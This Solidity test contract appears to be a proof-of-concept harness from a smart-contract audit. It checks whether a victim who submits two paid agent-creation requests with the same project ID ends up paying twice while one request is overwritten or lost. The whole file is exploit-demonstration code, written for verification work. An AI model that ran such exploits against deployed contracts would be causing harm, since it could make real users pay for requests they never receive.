// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_205_L01_r1 is ExhibitHarness {
    address victim = makeAddr("victim");
    address attacker = makeAddr("attacker");
    address feeWallet = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
        _victim(victim);
        _attacker(attacker);
        _protocol(feeWallet);
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
    }

    function exploit() internal override {
        _setup();

        bytes32 pid = bytes32(0x2723a34e38d0f0aa09ce626f00aa23c0464b52c75516cf3203cc4c9afeaf2980);
        string memory prop = "proposal";
        string memory url1 = "https://server1.example";
        string memory url2 = "https://server2.example";

        // first paid request (block N)
        vm.prank(victim);
        bytes32 rid1 = blueprint.createAgentWithToken(pid, prop, address(0), url1, address(mockToken));

        // second paid request, next block, same projectId/proposal, different serverURL
        vm.roll(block.number + 1);
        vm.prank(victim);
        (bool ok2, bytes memory ret) = address(blueprint).call(
            abi.encodeWithSelector(
                blueprint.createAgentWithToken.selector, pid, prop, address(0), url2, address(mockToken)
            )
        );
        assertTrue(ok2, "second createAgent reverted - no duplicate possible, claim false");
        bytes32 rid2 = abi.decode(ret, (bytes32));

        // victim paid twice
        assertEq(mockToken.balanceOf(feeWallet), 200e18, "victim did not pay twice");

        // claimed harm: first request overwritten / unusable
        assertTrue(rid1 == rid2 || rid1 == bytes32(0), "requestIDs distinct - no overwrite");

        // worker tries to pick up both; only one should work per claim
        vm.prank(workerAddress);
        (bool okPick1,) = address(blueprint).call(
            abi.encodeWithSelector(blueprint.submitDeploymentRequest.selector, pid, rid1)
        );
        vm.prank(workerAddress);
        (bool okPick2,) = address(blueprint).call(
            abi.encodeWithSelector(blueprint.submitDeploymentRequest.selector, pid, rid2)
        );
        assertTrue(!(okPick1 && okPick2), "both requests usable - no lost request, claim false");
    }
}
